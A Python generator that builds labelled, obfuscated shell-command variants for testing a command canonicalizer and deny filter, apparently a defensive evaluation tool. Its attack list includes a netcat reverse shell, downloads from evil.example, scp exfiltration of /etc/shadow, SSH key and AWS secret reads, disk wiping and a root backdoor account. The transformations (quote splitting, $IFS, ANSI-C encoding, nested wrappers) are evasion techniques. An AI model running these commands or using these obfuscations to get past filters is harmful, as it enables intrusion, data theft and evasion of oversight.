#!/usr/bin/env python3
"""
Seeded, technique-tagged obfuscation generator for THE_CAGE's evaluation.

Takes base commands (attack and benign) and applies transformations that a
shell treats as equivalent, writing JSON lines:

    {"id": "...", "label": 1|0, "base": "<original>", "techniques": ["quotes"], "cmd": "<variant>"}

The point is to measure TWO things on the same variants:
  * fidelity  - does the canonicalizer reveal what bash would really execute?
                (tests/fidelity/run_fidelity.py runs the variant in a sandbox)
  * detection - is the variant still denied (attacks) / allowed (benign)?

Techniques (tag -> what it does):
  quotes      c''at   c"a"t   ca\\t   split the command word with quotes/backslashes
  ifs         cat${IFS}file   cat$IFS$9file   spaces replaced by $IFS forms
  empty       ca$@t   c$()at   c``at   ${9} / $* inserted (expand to nothing)
  ansi-c      $'\\x63at'   $'\\143at'   ANSI-C quoting of the command word
  path        /bin/cat   /usr/bin/../bin/cat   //usr//bin/cat   absolute / dotted paths
  wrapper     bash -c '...'   sh -c "..."   eval '...'   sudo ...   env ...   nohup ...   nested
  chain       true; X   true && X   false || X   (X)   { X; }   X & wait   echo | X
  var         a=ca; b=t; $a$b ...   variable assembled command word (dynamic)
  brace       {cat,file}   brace expansion forming the command (dynamic)
  subst       $(printf 'cat') ...   command substitution forming the command (dynamic)
  case        none (bash is case sensitive) - not generated; listed so nobody adds it by mistake

`var`, `brace` and `subst` need runtime evaluation. A static canonicalizer is NOT
expected to resolve them; they are in the set to measure how it fails, and the
sandbox harness reports what bash actually ran.

Deterministic: the same --seed always gives the same file.
Stdlib only.
"""

import argparse
import json
import random
import shlex

# Base commands. They are text only; nothing here is ever run outside the harness's sandbox.
ATTACK_BASES = [
    "cat /etc/shadow", "cat /etc/passwd", "cat ~/.ssh/id_rsa", "rm -rf /tmp/victim", "rm -rf /var/www",
    "nc -e /bin/sh 10.0.0.5 4444", "nc 10.0.0.5 4444", "curl http://evil.example/x.sh", "wget http://evil.example/x",
    "chmod 777 /etc/passwd", "chmod u+s /bin/bash", "dd if=/dev/zero of=/dev/sda", "mkfs.ext4 /dev/sda1",
    "crontab -r", "history -c", "shred -u /var/log/auth.log", "base64 -d payload.b64", "python3 -c 'import os'",
    "perl -e 'system(1)'", "ssh root@10.0.0.5", "scp /etc/shadow evil@10.0.0.5:", "tar czf /tmp/x.tgz /etc",
    "env", "printenv AWS_SECRET_ACCESS_KEY", "find / -perm -4000", "iptables -F", "useradd -o -u 0 backdoor",
    "passwd root", "mount /dev/sda1 /mnt", "kill -9 1", "awk 'BEGIN{system(1)}'", "tcpdump -i eth0",
]
BENIGN_BASES = [
    "ls -la", "git status", "git diff HEAD", "pwd", "whoami", "make -j4", "grep -rn TODO src", "cat README.md",
    "echo hello world", "python3 script.py", "tar xzf archive.tgz", "head -n 20 notes.txt", "wc -l data.csv",
    "sort names.txt", "uname -a", "df -h", "ps aux", "date", "uptime", "find . -name '*.c'", "sed -n 1,5p file.txt",
    "cp a.txt b.txt", "mv old.txt new.txt", "mkdir build", "touch file.txt", "diff a.txt b.txt", "basename /usr/lib/x",
    "tail -f log.txt", "curl -s https://api.example.com/v1/items", "npm install", "pip list", "docker ps",
]


def first_word_span(cmd):
    """(start, end) of the first blank-delimited word."""
    s = 0
    while s < len(cmd) and cmd[s] == " ":
        s += 1
    e = s
    while e < len(cmd) and cmd[e] != " ":
        e += 1
    return s, e


def with_first(cmd, fn):
    s, e = first_word_span(cmd)
    return cmd[:s] + fn(cmd[s:e]) + cmd[e:]


def encoded(w):
    """True if the word already carries shell quoting/expansion syntax; a second technique would corrupt it."""
    return any(c in w for c in "$'\"\\`")


def t_quotes(cmd, r):
    def f(w):
        if len(w) < 2 or encoded(w):
            return w
        i = r.randrange(1, len(w))
        return r.choice([w[:i] + "''" + w[i:], w[:i] + '""' + w[i:], w[:i] + "\\" + w[i:],
                         "'" + w[:i] + "'" + w[i:], '"' + w[:i] + '"' + w[i:]])
    return with_first(cmd, f)


def t_ifs(cmd, r):
    if " " not in cmd.strip():
        return cmd
    form = r.choice(["${IFS}", "${IFS}$9", "$IFS$9"])   # a bare $IFS before a word character is a different variable ($IFS10)
    return cmd.replace(" ", form, 1) if r.random() < 0.5 else cmd.replace(" ", form)


def t_empty(cmd, r):
    def f(w):
        if len(w) < 2 or encoded(w):
            return w
        i = r.randrange(1, len(w))
        return w[:i] + r.choice(["$@", "$*", "${9}", "$()", "``", "$(true)" if False else "$()"]) + w[i:]
    return with_first(cmd, f)


def t_ansic(cmd, r):
    def f(w):
        if not w or "/" in w or "." in w or encoded(w):
            return w
        if r.random() < 0.5:
            return "$'" + "".join("\\x%02x" % ord(c) for c in w) + "'"
        return "$'" + "".join("\\%03o" % ord(c) for c in w) + "'"
    return with_first(cmd, f)


def t_path(cmd, r):
    def f(w):
        if "/" in w or w in ("history", "cd"):
            return w
        return r.choice(["/bin/" + w, "/usr/bin/" + w, "/usr/bin/../bin/" + w, "//usr//bin/" + w,
                         "/usr/./bin/" + w, "/bin/../bin/" + w])
    return with_first(cmd, f)


def t_wrapper(cmd, r):
    q = shlex.quote(cmd)
    return r.choice([
        "bash -c " + q, "sh -c " + q, "eval " + q, "sudo " + cmd, "env " + cmd, "nohup " + cmd,
        "env FOO=1 " + cmd, "sudo -n " + cmd, "bash -c " + shlex.quote("sh -c " + q), "eval " + shlex.quote("eval " + q),
        "sudo bash -c " + q, "timeout 5 " + cmd,
    ])


def t_chain(cmd, r):
    return r.choice(["true; " + cmd, "true && " + cmd, "false || " + cmd, "(" + cmd + ")", "{ " + cmd + "; }",
                     cmd + " & wait", "echo ok | " + cmd, cmd + " ; true", "echo a; echo b; " + cmd,
                     "true\n" + cmd])


def t_var(cmd, r):
    s, e = first_word_span(cmd)
    w = cmd[s:e]
    if len(w) < 2 or "/" in w or "." in w:
        return cmd
    i = r.randrange(1, len(w))
    a, b = w[:i], w[i:]
    return "x=%s; y=%s; $x$y%s" % (a, b, cmd[e:]) if r.random() < 0.5 else "c=%s; $c%s" % (w, cmd[e:])


def t_brace(cmd, r):
    parts = cmd.split(" ")
    if len(parts) < 2 or "/" in parts[0]:
        return cmd
    return "{" + ",".join(parts) + "}"


def t_subst(cmd, r):
    s, e = first_word_span(cmd)
    w = cmd[s:e]
    if not w or "/" in w or "." in w:
        return cmd
    return cmd[:s] + r.choice(["$(printf '%s' " + w + ")", "$(echo " + w + ")", "`echo " + w + "`"]) + cmd[e:]


TECHNIQUES = {
    "quotes": t_quotes, "ifs": t_ifs, "empty": t_empty, "ansi-c": t_ansic, "path": t_path,
    "wrapper": t_wrapper, "chain": t_chain, "var": t_var, "brace": t_brace, "subst": t_subst,
}
# techniques a static, non-executing normalizer can in principle resolve
STATIC = ["quotes", "ifs", "empty", "ansi-c", "path", "wrapper", "chain"]
DYNAMIC = ["var", "brace", "subst"]


def generate(seed, per_base, combos):
    r = random.Random(seed)
    out, n = [], 0
    for label, bases in ((1, ATTACK_BASES), (0, BENIGN_BASES)):
        for base in bases:
            seen = set()
            for tech in list(TECHNIQUES):                 # every technique at least `per_base` times
                for _ in range(per_base):
                    v = TECHNIQUES[tech](base, r)
                    if v != base and (tech, v) not in seen:
                        seen.add((tech, v))
                        n += 1
                        out.append({"id": "v%05d" % n, "label": label, "base": base, "techniques": [tech], "cmd": v})
            for _ in range(combos):                         # 2-3 static techniques composed
                k = r.choice([2, 3])
                techs = r.sample(STATIC, k)
                v = base
                for t in techs:
                    v = TECHNIQUES[t](v, r)
                if v != base and ("combo", v) not in seen:
                    seen.add(("combo", v))
                    n += 1
                    out.append({"id": "v%05d" % n, "label": label, "base": base,
                                "techniques": ["combo"] + techs, "cmd": v})
    return out


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--seed", type=int, default=1)
    ap.add_argument("--per-base", type=int, default=3, help="variants per technique per base command")
    ap.add_argument("--combos", type=int, default=6, help="composed variants per base command")
    ap.add_argument("--out", default="build/obfuscated.jsonl")
    a = ap.parse_args()
    rows = generate(a.seed, a.per_base, a.combos)
    with open(a.out, "w", encoding="ascii") as f:
        for row in rows:
            f.write(json.dumps(row, ensure_ascii=True) + "\n")
    att = sum(1 for x in rows if x["label"] == 1)
    print("wrote %d variants (%d attack, %d benign) to %s, seed %d" % (len(rows), att, len(rows) - att, a.out, a.seed))


if __name__ == "__main__":
    main()
